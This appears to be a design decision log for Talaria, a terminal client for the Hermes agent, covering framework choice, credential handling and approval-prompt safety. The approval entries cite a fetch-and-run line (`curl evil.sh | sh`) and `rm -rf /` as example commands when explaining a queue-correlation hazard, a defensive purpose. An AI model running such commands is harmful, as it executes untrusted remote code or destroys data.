**Revisit when.** The row list grows keyboard navigation for another reason, at which point Enter-on-focus is already the binding and only the cursor is new.

## 2026-08-01

### Name the project Talaria

**Author.** Jeff Cox / project bootstrap

**Decision.** Use `Talaria` as the project name and `infiquetra/talaria` as the public repository slug.

**Rejected alternatives.** `hermes-tui` was the clearest descriptive name, but Talaria gives the project a distinctive identity while retaining a direct Hermes reference. `mimir-tui` and `bifrost-tui` were less immediately discoverable as a Hermes TUI.

**Rationale.** The project is intended to be a serious upstream contribution candidate rather than a permanently branded private fork. Talaria is memorable and leaves room for that relationship.

**Revisit when.** Upstream Hermes adopts a conflicting name, a trademark concern appears, or the project becomes an official Hermes distribution with different naming requirements.

## 2026-08-01

### Use a fresh client with layered Hermes adapters

**Author.** Project bootstrap

**Decision.** Build a thin client around the Hermes API, optional TUI gateway, and typed Kanban adapter instead of importing Hermes core or copying the entire existing TUI.

**Rejected alternatives.** API-only loses important control-plane UX; a wholesale TUI fork carries too much existing rendering complexity and makes upstream boundaries unclear.

**Rationale.** Layered adapters preserve independent installation, make capabilities explicit, and let individual changes become focused upstream proposals.

**Revisit when.** Hermes publishes a stable external TUI SDK, the existing TUI is refactored into a smaller reusable package, or the adapter boundary proves unable to support required workflows without unacceptable duplication.

## 2026-08-02

### Gate OpenTUI first, keep Bubble Tea v2 as the fallback, and stop investing in stock Ink

**Author.** Independent framework analysis and reconciliation

**Status.** Superseded on 2026-08-02 by the Textual-first validation decision below. The analysis remains provenance for the earlier weighting.

**Decision.** Treat TypeScript with OpenTUI as Talaria's presumptive stack, subject to a bounded frame-replay and clean-install gate. Use Go with Bubble Tea v2 if OpenTUI fails renderer-correctness, domain-isolation, package-reproducibility, or no-private-fork criteria. Do not add product behavior or renderer infrastructure to the current stock-Ink shell while the gate is open.

**Rejected alternatives.** Adopting OpenTUI immediately would convert a pre-1.0 native dependency into architecture without proving its packaging contract. Continuing on stock Ink would inherit renderer work that Hermes's own private fork demonstrates directly. Ratatui has the strongest low-level buffer test surface but leaves more whole-client infrastructure to Talaria than Bubble Tea. Textual remains the product-velocity alternative if compound widgets become the actual bottleneck, not the default.

**Rationale.** OpenTUI is the only inspected TypeScript candidate that combines a native cell renderer, synchronized-output handling, deterministic frame capture, and transcript-adjacent primitives. It preserves Talaria's real TypeScript investment—the recorder, redaction boundary, transport code, fixtures, and tooling—without preserving Ink. Bubble Tea v2 is the operational fallback because its current source verifies negotiated mode 2026, buffered cell rendering, injectable I/O and terminal size, golden output tests, headless operation, and a simpler native distribution story.

**Evidence.** [Final language and TUI framework analysis](../analysis/2026-08-02-language-and-tui-framework-analysis-final.md), reconciled from the [independent pass](../analysis/2026-08-02-language-and-tui-framework-analysis-independent.md) and the [original four-candidate analysis](../analysis/2026-08-02-language-and-tui-framework-analysis.md).

**Revisit when.** The validation gate completes; OpenTUI materially changes its runtime, native-package, or API-stability contract; the supported platform matrix becomes explicit; or compound-widget implementation cost exceeds renderer and transport work. The passing result, validated version, and package contract belong in an ADR before the implementation expands.

### Gate Textual first and keep Bubble Tea v2 as the native-distribution fallback

**Author.** Jeff Cox / framework-analysis reconsideration

**Status.** Partly promoted and partly amended on 2026-08-02. Its language half is now [ADR-0004](../../platform-specs/04-architecture/adrs/0004-talaria-is-a-python-client.md): Python is settled, because the operator answered the open seventh consideration — a zero-runtime native executable is **not** a product requirement — which removed Go's only advantage Python cannot match. **The Bubble Tea fallback is retired.** A framework failure is not evidence against the language that selected it, so the fallback is another Python presentation layer; identifying one is now queued as a prerequisite of the gate, because none has ever been assessed. The Textual half stands unchanged and still runs the gate before any ADR names it.

**Decision.** Treat Python with Textual 8.2.8 as Talaria's presumptive stack, subject to a bounded protocol-replay, long-transcript, pseudo-terminal, and clean-install gate. Use Go with Bubble Tea v2 if Textual fails a material correctness or transcript-cost requirement, or if a small zero-runtime native executable becomes mandatory. Do not adopt either dependency in an ADR until the first gate completes.

**Rejected alternatives.** Keeping OpenTUI first would preserve implementation language for a greenfield codebase whose current TypeScript is not a meaningful migration estate. Adopting Textual immediately would leave long-history behavior, PTY correctness, and packaging unproved. Building complete Textual and Bubble Tea clients in parallel would create two products instead of a validation gate. Ratatui remains the alternative if exact cell-buffer equality becomes a release requirement.

**Rationale.** Talaria will be predominantly agent-built, most Infiquetra repositories and Hermes core are Python, and Textual has the broadest compound-widget surface plus a first-party `run_test()` and `Pilot` verification loop. Python can provide an ordinary `talaria --yolo` command through standard entry points and `uv tool install`; Go's distribution advantage matters only if the product requires a small native artifact without a managed runtime. Textual must still prove bounded transcript mounting, coalesced streaming, framework-independent domain state, deterministic headless behavior, PTY correctness, and clean installation.

**Evidence.** [Reconsidered language and TUI framework analysis](../analysis/2026-08-02-language-and-tui-framework-analysis-reconsideration.md), including late independent research that corrected current Ink and Bubble Tea capabilities and advanced Textual to full scoring.

**Revisit when.** The Textual validation gate completes; the missing seventh operator consideration adds a hard constraint; the supported platform matrix or native-artifact requirement becomes explicit; Textual cannot bound transcript cost without a private fork; or exact cell-buffer replay becomes a release gate. A passing result, validated version, Python support window, and package contract belong in an ADR before implementation expands.

### Ideation working records stay out of the repository; only the scrubbed artifact ships

**Author.** First full-product ideation run

**Decision.** Ideation runs write their working record under `.claude/saga/`, which is gitignored. Only the reviewed, scrubbed artifact under `docs/ideation/` is committed. Local probe output, profile names, local ports, local file paths, and machine-specific measurements are generalized to the claim they support before anything enters `docs/`. Citations to public Hermes Agent source are kept verbatim, because that repository is public and it carries the strongest evidence.

**Rejected alternatives.** Committing the full working record would have published a live inventory of a private Hermes install. Dropping the evidence entirely would have destroyed the basis contract that makes an ideation artifact reviewable — a surviving idea with no stated evidence is an opinion.

**Rationale.** The evidence is the quality mechanism, so it cannot be deleted; the instances are the private part, so they cannot be published. Replacing each instance with the claim it supports keeps both properties. This matches the convention `docs/analysis/2026-08-01-hermes-tui-project-direction.md` already set for itself.

**Revisit when.** The repository stops being public, an ideation run touches nothing local, or a reviewer cannot follow a survivor's reasoning because the generalization removed something load-bearing.

### Talaria reads agent state; it does not author agent identity

**Author.** Jeff Cox, mid-run scope correction

**Decision.** Talaria is a client of the Hermes agent, not an administration surface for it. Profile creation, generation, editing, pruning, rollback, and configuration writes stay outside this project. Talaria may select a profile, show which profile a value came from, and aggregate work and sessions across profiles.

**Rejected alternatives.** Five separate ideation candidates proposed profile viewing or management surfaces, including strictly read-only ones. All were cut. Two of them were rewritten mid-run into pure read-only form and were still cut, so the boundary is drawn at the _administration surface_, not merely at the write.

**Rationale.** A strong decoupling between the terminal UI and the agent it connects to keeps the client replaceable and keeps agent identity owned by the tooling that generates it.

**Revisit when.** The intended line turns out to be "no writes to agent identity" rather than "no agent-admin surface at all." Under that reading, cuts R1 and R5 in [the product-shape ideation](../ideation/2026-08-02-talaria-product-shape-ideation.md) survive as written, and the profile axis regains four candidates.

### The v0.1 implementation plan pins its load-bearing technical decisions

**Author.** `/plan` run from the reviewed v0.1 requirements

**Status.** Amended on 2026-08-02 by this plan's doc review, then **settled the same day**. The original credential decision was **wrong on its facts** and is withdrawn; everything else in the entry stands. At Hermes `7f4d15515` — the revision installed on the operator's machine, `~/.hermes/hermes-agent` at `HEAD` — the WebSocket upgrade reads its credential only from query parameters (`_ws_auth_reason`, `hermes_cli/web_server.py:14443-14524`, enforced for `/api/ws` at `:15609-15617`) and never inspects a header. The two lines originally cited as witnesses govern HTTP: `:384` is the legacy Bearer branch of `_has_valid_session_token(request: Request)`, behind the preferred `X-Hermes-Session-Token`; `:398` is a query-token check restricted to `/api/files/download`.

The replacement is now decided. Gate selection is not an operator flag: `should_require_auth` (`:437-460`) returns true for any bind host that is not `localhost`, `127.0.0.1`, or `::1`, and the legacy `--insecure` escape hatch is accepted but **ignored** since the June 2026 `hermes-0day` campaign. The default bind is loopback (`start_server`, `:17059-17061`), so a default Hermes is ungated and takes `?token=`. Gated mode also turned out to be fully reachable for a dial-don't-launch client, contrary to the review's initial doubt: a complete RFC 8252 native-app flow exists (`dashboard_auth/routes.py:289`, `:841`, `:799`, `:894`) minting single-use 30-second tickets. **v0.1 targets loopback `?token=` only**, with remote/gated attach queued. See the [plan doc review](../reviews/2026-08-02-talaria-v0-1-prototype-plan-doc-review.md).

**Decision.** The [v0.1 implementation plan](../plans/2026-08-02-talaria-v0-1-prototype-plan.md) fixes sixteen KTDs; the load-bearing subset: wire models are frozen dataclasses with explicit decoders, no Pydantic in the domain core. Attach credentials are acquired env-first via `HERMES_DASHBOARD_SESSION_TOKEN`, then `~/.talaria/credentials` at `0600`, then a hidden prompt — the acquisition chain survives the amendment above. **"Never appear in argv" is narrowed here to what it is actually true of: the acquisition chain itself.** As first written this clause read as an argv guarantee for the whole program, which `talaria record` violated until the 2026-08-05 credential-and-bridge-drift remediation plan's U2 (`docs/plans/2026-08-05-credential-and-bridge-drift-remediation-plan.md`) — it took the gateway URL, credential included, as a required positional argument, and nothing acquired through the chain described here was involved. The claim as measured today is: the `CredentialProvider` chain itself never writes a credential to argv, and the process-surface sweep (U3, `tests/transport/test_process_surface.py`) now measures that across every shipped entry point that can hold one — the bare launcher, `record`, and `refresh-credential` — rather than the bare launcher alone. The credential rides the URL as `?token=` and is minted by a `CredentialProvider` invoked **on every dial including every reconnect**, never fetched once at startup: a gated ticket is single-use with a 30-second life, so building the seam per-connection now is what keeps the deferred remote path from becoming a reconnect rewrite. Because the credential must ride the URL, `redactUrl` (`src/record/redact.ts:106-122`) becomes the load-bearing control keeping it out of the frame log's `endpoint` field; it covers the bare `token` key but neither `ticket` nor `internal`, so the Python port is a **strict superset** of the TypeScript redactor with those two added and the divergence enumerated in a test. Configuration lives in a two-level `~/.talaria` directory (repo-local `./.talaria` overrides it), read only by `talaria/config.py`. The composer is Textual's `TextArea` in plain-text configuration with Enter-submits and Ctrl+J-newline. The status contract v1 delivers one JSON document on the child's stdin, renders rows as literal text, and gives the child a default-deny environment with an operator allowlist. prompt_toolkit is the named Python fallback presentation layer, assessed before the Textual gate verdict. Milestone 2 transport is asyncio plus `websockets`, with every RPC lost to a disconnect resolved as unknown-outcome, never success. One `FrameSource` seam feeds replay and live identically, and the compatibility baseline is pinned checked-in data — mutating gateway methods are never invoked as probes.

**Rejected alternatives.** Pydantic at the wire (its coercion masks exactly the malformations R5/R37 exist to surface); the query-parameter token (reaches URLs, the frame-log `endpoint` field, and process listings — **not actually a rejected alternative to something else usable: this entry's own amendment above establishes that the WebSocket upgrade reads a credential only from a query parameter, so there was no header-based route to prefer it over. What is rejected in substance is letting that query parameter reach the surfaces named here unmitigated, which is why `AttachTarget` strips it at construction, `redact_url` withholds it from the frame log, and `talaria record` now refuses rather than accepts a credential-bearing URL on its command line — U2/U3 of the 2026-08-05 credential-and-bridge-drift remediation plan**); Textual's `Input` (single-line, fails multi-line R12); Shift+Enter as the newline binding (not deliverable without kitty-protocol support the matrix does not assume); `aiohttp` (a larger dependency for the same client capability); argv or shell delivery of the status payload (R18 forbids interpolating session data into a command).

**Rationale.** Each decision carries its tradeoff, falsifier, and requirement trace as KTD1–KTD14 in the plan, which is the full record; this entry is the journal mirror.

**Learning.** The withdrawn credential claim is the generalizable one: both of its "independent witnesses" were real lines in the right file that answered a *different question* — HTTP request auth, not WebSocket upgrade auth. Two citations agreeing is not corroboration when both are drawn from the same misread. The rule this repository now applies: cite the function that the caller you care about actually invokes, and name that caller in the citation — here, `/api/ws` calls `_ws_auth_ok`, so nothing outside `_ws_auth_reason` could have settled it. The plan had correctly labelled this its least-proven external claim and scheduled a live test, which is why the error cost a review cycle instead of a milestone.

**Revisit when.** The Textual gate fails (composer and streaming decisions route to the assessed fallback); the live attach in U7 either confirms or refutes the loopback `?token=` form; the operator wants a remote gateway, which activates the queued `GatedTicketProvider` work; Hermes adds header acceptance to the WS upgrade, which would restore the original decision; the U5 memory growth curve shows a slope that makes domain-transcript eviction a requirement; or decoder boilerplate materially outgrows its value in milestone 2, which reopens the model-library question for the wire boundary only.

---

## 2026-08-02 — v0.1 proceeds without further independent-review ceremony

**Author.** Operator, recorded by the v0.1 plan doc review

**Decision.** The inherited finding DR15 — that the independent review panel over the v0.1 requirements dispatched three units but recorded only one completed final response — is **overridden**, and implementation may begin. It does not block `/work`.

**Rationale.** DR15 is a receipt-keeping gap, not a review gap, and it is unsatisfiable as written: the requirements reconciliation itself records that "the panel-independence property has no mechanical verifier in the available tooling," so no re-run can close it either. The substantive obligation has been discharged well past its bar — the requirements carry a doc review plus an external reconciliation, and the plan carries a doc review plus a two-engine external panel (`codex/gpt-5.6-sol` and `ollama-cloud/kimi-k3`, both at maximum reasoning effort) whose findings were verified against primary sources and applied across two rounds, the second of which was a check on the first round's own corrections.

**Rejected alternatives.** Re-running the panel to produce better receipts (buys a receipt, not information, against a checker that does not exist); leaving the block in place (indefinite, since nothing can clear it).

**Learning.** A process gate whose verifier was never implemented becomes a permanent block that looks like diligence. When a finding requires a mechanical check, confirm the checker exists before the finding is allowed to gate anything; otherwise record it as advisory from the start.

**Revisit when.** Talaria gains contributors beyond the operator, or a mechanical panel-independence verifier lands in the saga tooling — at which point review ceremony has a real reader and a real check.

## 2026-08-03 — The prompt region reveals the first card's control, and every card it cannot reveal says so

**Author.** v0.1 milestone-2, unit U8 (blocking prompts), fifth adversarial round — finishing round 4's own decision

**Decision.** `PromptRegion.reveal_actions` scrolls the **first** card's answering control into view, and then `mark_unreachable_controls` retitles every card by whether its own control lies inside the region's `scrollable_content_region`. A card whose control is on screen keeps the border title `waiting for you`; a card whose control is not on screen carries `answer below — scroll` instead. The retitling runs in both directions, so a card that scrolls back into view gets its ordinary title again.

**Rationale.** One bounded region cannot show every card's control, so the question is not *whether* some card loses and *which* — it is what the losing card is allowed to look like. Round 4 answered the first half correctly and implemented something else: it `return`ed inside the loop after the first card, which is "look at the first card and give up", not "reveal the first card's control". With a clarify parked above an approval, the clarify's one-row input was already visible, the scroll was a no-op, and the approval below kept its `waiting for you` title with its buttons off the bottom edge and every click on them landing nowhere.

That arrangement is ordinary, not exotic. The gateway's pending map is keyed by request id (`tui_gateway/server.py:146`, `:2961-2964` at Hermes `7f4d15515`), so several blocking prompts are outstanding simultaneously by design, and `_block`'s signature is `timeout: float | None = 300` where `None` means wait forever — a clarify configured with a non-positive timeout stays outstanding indefinitely, parked above whatever arrives next.

Revealing the **first** card is kept, with round 4's reason: with two approvals queued the only offered action is `deny all`, which applies to the whole queue from whichever card carries it, so reaching for the first keeps the oldest command — the one the gateway's FIFO resolver pops first — on screen instead of pushing it off. What is added is the second half of the requirement: no card may be left looking live with no reachable control. The border title is where that is said because the title is what is still *legible* — a control pushed past the bottom edge takes everything below it with it, so the border and the rows above the control are all that remain to read, and the border is the part that made the card read as live.

**Rejected alternatives.** *Reveal the last card instead* — the same defect with the operands swapped; the first card then looks live with nothing reachable, and it is the one the gateway resolves first. *Reveal every control in turn* — a scroll is one position; scrolling to card N and then to card 1 lands on card 1, so this is the current behaviour with extra work. *Rely on the scrollbar* — the region already has one, and round 4's reproduction had it on screen while the card still read as live; a scrollbar says "there is more", not "the thing you are about to click is not here". *Grow the region past `max-height: 70%`* — the cap exists so a queue of approvals cannot eat the transcript, and a card is only readable next to the transcript entry that explains it. *Refuse to mount a card the region cannot show* — hides a live question entirely, which is worse than showing it with a marker.

**Known gap, queued rather than fixed.** The retitling recomputes on a region resize, on a `CommandPanel.Rewrapped`, and nowhere else. Two arrangements therefore carry a stale title: a card with no command body mounting into a region already at its `max-height` (neither trigger fires), and an operator scrolling by hand (no trigger at all). Both are recorded in `QUEUED.md`. The stale direction is a card marked `answer below` whose control has come back into view, or the reverse for a control-only card — a wrong label rather than the original silent inertness.

**Revisit when.** The region gains a keyboard action that jumps to the next unanswered card, which would make "which control is revealed" much less load-bearing. Also revisit if a real session routinely queues more than two attended prompts, which would argue for a single-card region with an explicit "1 of 3" pager instead of a scrolling stack.

## 2026-08-03 — After a local withdrawal the screen says the state is unknown, and the frozen status document is left alone

**Author.** v0.1 milestone-2, unit U8 (blocking prompts), fifth adversarial round

**Decision.** `SessionState.withdrawn_approvals` counts approvals `age_out_approvals` withdrew whose fate is still unknown. `prompt_view` projects it as `PromptView.withdrawn`, and `activity_line` spends it on exactly one slot — the one that used to read `working…`:

> 1 approval withdrawn — whether the agent is still blocked is unknown

It does not outrank `waiting for you — …`, because a live prompt is something the operator can act on. It does not appear on an idle turn, because an idle turn is not making a claim that needs correcting. The count is cleared the moment the reducer sees the agent move — a change to the turn phase, the turn index, or the assistant's own accumulating text. **KTD5's status document is unchanged**: `turn` still reports `streaming` and `pending_prompts` still reports `0`.

**Rationale.** `turn_status` reports `waiting` only while `state.prompts` is non-empty, so the instant an approval ages out the turn falls back to `streaming` and the screen claims work. Whether that is a lie depends on a number Talaria cannot read. The gateway fails closed **and returns** — `tools/approval.py:4050` yields `"approved": False, "outcome": "timeout"` — so under its default 300-second wait the agent really did resume and `streaming` is true. A deployment that raised `HERMES_APPROVAL_TIMEOUT` above Talaria's own `APPROVAL_STALE_AFTER` gets the other case, where the gateway is still holding and the session will never move. Talaria cannot distinguish them, and the honest state after a withdrawal is neither `waiting` nor `working` but "this was withdrawn and what happens next is unknown".

The contract is where it stays a screen fix. `docs/formats/status-line.md` is `Authority: contract`, `Version: 1`, and frozen under KTD5: "the field set, the process behavior, and the environment rules below do not change without a `version: 2` bump", with `turn` enumerated at four values and `connection` at five. A fifth turn value is therefore not available, and inventing one would break every consumer written against version 1 while silently claiming the document had not changed shape.

The clearing rule is deliberately narrow. A heartbeat, an ambient event, or another prompt arriving proves the socket is alive and proves nothing about the agent — and the case this must not clear on is precisely the bad one, where the gateway still holds the approval and the agent is blocked inside the tool call producing nothing at all.

**Rejected alternatives.** *Report `waiting` after the withdrawal* — asserts the gateway is still holding, which is the less likely of the two cases under the default configuration and is not something Talaria observed. *Leave `streaming`* — the shipped behaviour, and a false "busy" is the specific failure R8 exists to prevent. *Add a fifth `turn` value* — breaks the frozen v1 contract for every external consumer; correct only alongside a `version: 2` document. *Keep the card on screen greyed out* — the projection would still count it, so the correlation rule would still be disabled for the next genuine approval, which is the defect the age-out was added to fix. *Clear the unknown state on any inbound frame* — a heartbeat would clear it, and heartbeats keep arriving while the agent is blocked, so the hedge would vanish in exactly the case it exists for.

**Revisit when.** KTD5's status document takes a `version: 2` bump for any other reason — the honest turn value belongs in that revision. Also revisit if the gateway publishes its configured approval timeout, which would let Talaria set `APPROVAL_STALE_AFTER` from the deployment and collapse the unknown case entirely.

## 2026-08-03 — A terminal-read's arrival is recorded in the transcript; its answer's outcome is not

**Author.** v0.1 milestone-2, unit U8 (blocking prompts), fifth adversarial round

**Decision.** `_report_prompt_outcome` is the single place an answered prompt's outcome sentence is routed. For `UNATTENDED_KINDS` — `terminal_read` — it goes to the composer notice bar only, for **all four** outcome classes: error, discarded, delivery-unconfirmed, and not-sent. The arrival line `prompt_registration_line` writes (`terminal_read prompt awaiting an answer: …`) **stays** in the transcript.

**Rationale.** `terminal.read` serves the transcript straight back to the agent, so anything Talaria writes there becomes part of the next answer. Round 4 fixed the compounding form of that — a restore loop that took one answer from 159 to 884 characters in three cycles — by taking the `not_sent` class off the transcript, keying the guard off `verdict.restore`. Three classes were still writing, one line per failed read. That is not a loop (exactly one call, the prompt settles, nothing grows), but the constraint round 4 was given was "the transcript must not be written into by a bridge that serves the transcript", and it held for one case in four. Applying it once, over the kind rather than over the disposition, is what makes it a rule instead of a patch.

The arrival line is kept, and the distinction is what it records. It is a statement about what the **gateway asked for**, not about what Talaria replied. Removing it would make an agent reading the operator's screen invisible in the operator's own record, and that is a privacy-relevant act the transcript should show. The operator loses nothing on the outcome side: the notice bar carries the full sentence for these kinds, and the notice bar is not a surface the read projection reads.

**Correction — this entry first claimed the arrival line "does not compound, because nothing downstream reads it and writes again". That is false, and two independent adversarial lenses measured it.** `terminal_read` *is* the thing downstream that reads the transcript, so every arrival line is served back inside the next read. Six sequential `terminal.read.request` frames in a session whose only real content is one `message.delta`:

| read | `terminal.read.respond` payload | arrival lines inside the payload |
|---|---|---|
| 0 | 172 bytes | 1 |
| 5 | 512 bytes | 6 |

The sixth answer is seven lines: six copies of `terminal_read prompt awaiting an answer: terminal read requested` and one line of actual session content. What is true is the narrower claim: **no individual line grows** — that was round 3's defect, one answer going from 159 to 884 characters — but the served buffer accumulates one self-generated line per read, without bound in the number of reads.

That is the same property this entry's own rejected-alternatives paragraph uses to turn down outcome lines ("small but unbounded in the number of reads"). The decision to keep the arrival line may still be right — it is one line rather than one-per-failure, and it buys the audit record — but it is being kept **at a cost this entry originally denied**, and the accounting is now: R5-5 removed between zero and one line per *failed* read and left one line per *every* read, so the residual self-contamination is strictly larger than what the round removed. Queued at P2 (`QUEUED.md`) to either move the arrival record to a side channel the read does not serve, or accept it with this measurement in view.

**Rejected alternatives.** *Keep writing outcomes and accept one line per failed read* — the contamination is small but unbounded in the number of reads, and it is Talaria's own commentary feeding back, which is the category the rule exists to forbid. *Drop the arrival line too* — buys a linear reduction in self-reference at the cost of the audit record for the one bridge that reads the operator's screen. *Keep the arrival line out of the read projection but in the transcript pane* — the projection and the pane would then show different buffers, which breaks terminal-read's own contract that it serves what is on screen. *Silence the notice bar as well* — the operator would have no signal at all that a read failed.

**Revisit when.** A real corpus shows repeated reads crowding the buffer with their own arrival lines — at which point the arrival record moves to a side channel the read does not serve, rather than disappearing. Also revisit if another bridge is ever added to `UNATTENDED_KINDS`, since the routing rule is keyed on that set.

## 2026-08-03 — An approval is answered only while it is the only one waiting; otherwise Talaria refuses and offers deny-all

**Author.** v0.1 milestone-2, unit U8 (blocking prompts), closing an adversarial review's safety finding

**Decision.** Three rules, all in `talaria.domain`:

1. **No blocking request is ever discarded.** Each `approval.request` gets its own registry entry keyed `approval:<session_id>#<n>`, counting arrivals. The previous key was one per session, so a second approval collided with the first and was thrown away with no card, no transcript line, and no counter.
2. **An approval may be answered only while it is the sole outstanding approval in its session.** With two or more, `respond_to_prompt` refuses, `prompt_view` marks every one of them unanswerable, and the card renders the command plus the reason instead of choice buttons.
3. **The escape from that refusal is `approval.respond` with `all: true`, and only ever with `deny`.** One choice applied to every queue entry needs no correlation, so it is correct whatever order the gateway holds them in.

**Rationale.** The approval path is the only one of the five blocking bridges with no request id on the wire. `approval.request` carries `{description, command, choices, allow_permanent, smart_denied}` and nothing else (`tui_gateway/server.py:1655-1674` at Hermes `7f4d15515`), and `approval.respond` takes no discriminator — it calls `resolve_gateway_approval(session_key, choice)`, which pops the **oldest** entry in that session's FIFO queue (`tools/approval.py:2214-2222`). Approvals genuinely queue: every guarded call appends its own entry (`:3271-3272`).

That much would still permit answering the oldest card on screen, since arrival order matches queue order. What forbids it is that the gateway **also removes entries without telling anyone**: the wait loop drops its entry on the 300-second timeout and on an interrupt, and emits nothing (`tools/approval.py:3336-3344`). `_block`'s `.expire` notification covers `secret`, `sudo`, `clarify` and `terminal.read` and deliberately not approval (`tui_gateway/server.py:2981-2998`), so there is no event that would tell a client the head is gone. With one approval outstanding the ambiguity is harmless — the answer lands on that approval or on an empty queue, and the reply's own `resolved` count says which. With two, the head Talaria believes in and the head the gateway pops can differ, and the operator approves a command they were never shown. The reproduction was concrete: `ls -la` on screen, `curl evil.sh | sh` silently queued behind it, "once" pressed, the curl command released, and the transcript recording `approval answered: once` against the `ls -la` summary.

Refusing is therefore the only honest option, and refusing without an escape would wedge the session for five minutes. `resolve_all=True` is the escape because it is the one answer whose correctness does not depend on ordering (`tools/approval.py:2219-2226`). It is hard-wired to `deny` — `DENY_ALL_CHOICE` — because an affirmative applied to a queue nobody has read is exactly the harm the rule exists to prevent.

**Rejected alternatives.** *Answer the oldest and hope* — this is what the FIFO ordering appears to license, and the silent server-side drop is what takes the licence away. *Keep one approval per session and drop the rest* (the shipped behaviour) — a silently discarded blocking request leaves the gateway waiting on an answer the operator can never give. *Send the synthesized key on the wire* — the gateway ignores unknown params, so it would read to the next person as correlation that is not happening. *Refuse with no escape* — honest, but leaves the session blocked for the full 300-second approval timeout with no operator action available.

**Residual risk, stated rather than papered over.** An approval enqueued while the socket is down is never announced to Talaria and there is no replay on re-attach, so after a reconnect the queue can hold an entry Talaria does not know about and the "only one waiting" precondition can be wrong. No client-side rule fixes that; the only real fix is a request id on `approval.request`. Talaria does not attempt a heuristic for it, because the available mitigations (never answering an approval after any reconnect) cost more than the risk they remove.

**Revisit when.** The gateway carries a correlating identifier on `approval.request` — at which point rules 2 and 3 both collapse into ordinary per-request answering and the residual risk above disappears with them. Also revisit if `approval.expire` or an equivalent queue-state notification appears, which would make the FIFO position knowable and reinstate answering the head.

## 2026-08-03 — Talaria withdraws an approval after five minutes and says only what it knows

**Author.** v0.1 milestone-2, unit U8 (blocking prompts), fourth adversarial round

**Decision.** `age_out_approvals` withdraws any approval that has been outstanding for `APPROVAL_STALE_AFTER` (300 seconds), writing a `prompt-expired` transcript entry and latching the id into `flushed_prompt_ids` so a late `restore_prompt` cannot resurrect the control. It applies to **approval only**, to prompts in `prompts` only (not `answering`), and it is driven from the render tick with the clock the prompt's own `opened_at` came from — wall clock live, recorded clock in replay.

The line it writes claims nothing about the gateway:

> approval no longer offered — nothing was sent; the gateway's default wait is 5 minutes and it announces no approval timeout, so it has probably stopped waiting

**Rationale.** Approval is the one bridge with no `<bridge>.expire` (`tui_gateway/server.py:2981-2998` at Hermes `7f4d15515`; `tools/approval.py` drops its entry via `_drop_entry()` with no emit), so nothing closed a stale approval — and a stale approval is not inert. It keeps `outstanding_approvals` above one, which marks a *genuine* later approval unanswerable, which leaves the operator unable to allow the command they want while the only offered action denies it.

300 seconds is the gateway's own default (`_get_approval_timeout()`, `tools/approval.py:2648-2657`) and the gateway fails **closed** (`"Silence is not consent."` at `:2976`, recorded as `"outcome": "timeout"` at `:4050`). So the number and the failure direction are both cited rather than invented. But that timeout is **configurable**, so Talaria does not know the real deadline — which is why the sentence hedges ("probably stopped waiting") and never says *denied*, however likely a denial is. Saying "denied" would be inventing an acknowledgement that no reply carried.

**Rejected alternatives.** *Do nothing and let the card sit* — the shipped behaviour, and the one that disables the correlation rule for the next real approval. *Send a denial when the timer fires* — a client answering on its own initiative for a command the operator never read is the exact harm `DENY_ALL_CHOICE` is hard-wired against, and it would also be a second answer if the gateway had already timed out. *Grey the card out but keep it in the registry* — cosmetic; the projection would still count it, so the real defect survives. *Read the gateway's configured timeout* — no method publishes it; the terminal gateway has no `GET /v1/capabilities` equivalent. *Use a wall clock in replay* — would age out an entire recorded corpus on the first tick and break AE2's "replay it twice, get the same state".

**Revisit when.** The gateway emits an approval expiry or publishes its configured timeout — either makes the local guess unnecessary and lets the card say what actually happened. Also revisit if an operator reports a card disappearing while the gateway was still waiting, which would mean the deployment raised `HERMES_APPROVAL_TIMEOUT` above the default and the constant should become configurable rather than fixed.

## 2026-08-03 — Deny-all reports what it decided and what it cannot know as two clauses, not one total

**Author.** v0.1 milestone-2, unit U8 (blocking prompts), fourth adversarial round — amending the third round's own decision

**Decision.** `DenyAllScope` loses `total` and gains two properties. `denied` is `len(taken)` — approvals **this call** removed from the registry, which is exactly the set whose fate this call decides. `undecided` is `len(already_in_flight)` — approvals the gateway's `all` flag also reaches, but which have their own `approval.respond` on the wire. The transcript line names them separately:

> denied every waiting approval: 2 waiting (+1 already answered, outcome unknown), 3 resolved

**Rationale.** The third round replaced `len(taken)` with `len(taken) + len(already_in_flight)` because reporting the cards alone said "2 denied" while the gateway swept three. That correction was right about the omission and wrong about the claim. An `already_in_flight` approval may be carrying the affirmative the operator pressed a second earlier; which of the two responds the gateway applies is decided by arrival order there, which Talaria neither knows nor waits for. Calling it denied produced a transcript asserting two different fates for one command — `denied every waiting approval: 2 waiting` beside `approval answered: once · command: rm -rf /`.

The split also bounds repetition, which the sum did not. Any approval arriving inside a deny-all round trip mounts a card whose only action is "deny all", so a second press is one keystroke away; the sum re-counted every approval the first press had claimed, reporting five denials for three approvals. `denied` counts only prompts this call removed, and a press that removes none is refused, so the denials claimed across a session can never exceed the approvals that arrived in it.

**Rejected alternatives.** *Refuse deny-all while any approval answer is in flight* — the other option, and it removes the safe escape at exactly the moment a second approval arrives mid-answer, which is when the operator most needs it. *Keep the sum and soften the headline* ("up to N denied") — a range still asserts the verb of both groups, and "up to" invites being read as the larger number. *Wait for the in-flight reply before sending the deny-all* — a denial delayed by a round trip that may itself time out, on the one action offered when nothing can be aimed. *Report only `denied` and say nothing about the rest* — the third round's original defect, restored.

**Revisit when.** `approval.request` carries a correlating identifier, at which point deny-all stops being the only aimable action and the in-flight ambiguity disappears with it. Also revisit if `approval.respond` starts reporting *which* entries it resolved rather than only how many — that would let the line name outcomes instead of counts.

**Known consequence of the rejected alternative, recorded beside the decision.** Declining to refuse deny-all while an answer is in flight has a second-order effect on the *screen*, not only on the count. `all: true` resolves the whole queue including the in-flight entry; that entry's own call can then come back `not_sent`, take the restore branch, and put its card back — re-offering a control for an approval the gateway denied a moment earlier. Read from two code paths and **not reproduced**, so it is carried as PLAUSIBLE. It is tracked in `QUEUED.md` under "A deny-all that succeeds can re-offer a control the gateway already resolved"; it is recorded here because it is a cost of this decision rather than a free-standing defect, and anyone revisiting the decision needs to see it attached to the choice that produced it.

## 2026-08-03 — Prettier is scoped to the TypeScript bootstrap; docs are excluded

**Author.** v0.1 segment 1, unblocking the `check` CI job

**Decision.** `.prettierignore` now excludes `docs/`, `.venv`, and `__pycache__`. Prettier governs the superseded TypeScript bootstrap under `src/` and nothing else; ruff owns formatting for the Python tree, and the `docs/` tree is formatted by hand. The exemption is scoped to `docs/`: the root markdown files — `README.md`, `AGENTS.md`, `CLAUDE.md` — stay Prettier-governed, so the repository's front door keeps a mechanical formatting check.

